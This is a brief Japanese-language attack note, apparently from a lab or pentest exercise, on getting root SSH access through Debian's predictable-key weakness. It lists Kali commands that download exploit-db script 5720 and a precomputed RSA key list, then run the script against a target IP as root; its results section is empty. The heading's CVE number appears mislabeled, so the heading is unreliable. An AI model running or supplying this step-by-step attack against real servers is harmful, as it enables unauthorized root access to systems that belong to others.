## CVE-2018-0166

対象ポート：22

[http://whitelily6u6.hateblo.jp/entry/2017/12/30/235718](http://whitelily6u6.hateblo.jp/entry/2017/12/30/235718)
上記を参考に攻撃

## Kali Linux

```
cd Downloads

// 攻撃ソースを取得
wget https://www.exploit-db.com/download/5720
mv 5720 5720.py

// 辞書攻撃のための鍵リストを取得
wget https://github.com/g0tmi1k/debian-ssh/raw/master/common_keys/debian_ssh_rsa_2048_x86.tar.bz2
tar jfx debian_ssh_rsa_2048_x86.tar.bz2

// 攻撃
python 5720.py rsa/2048/ [対象サーバIP] root

// 結果

```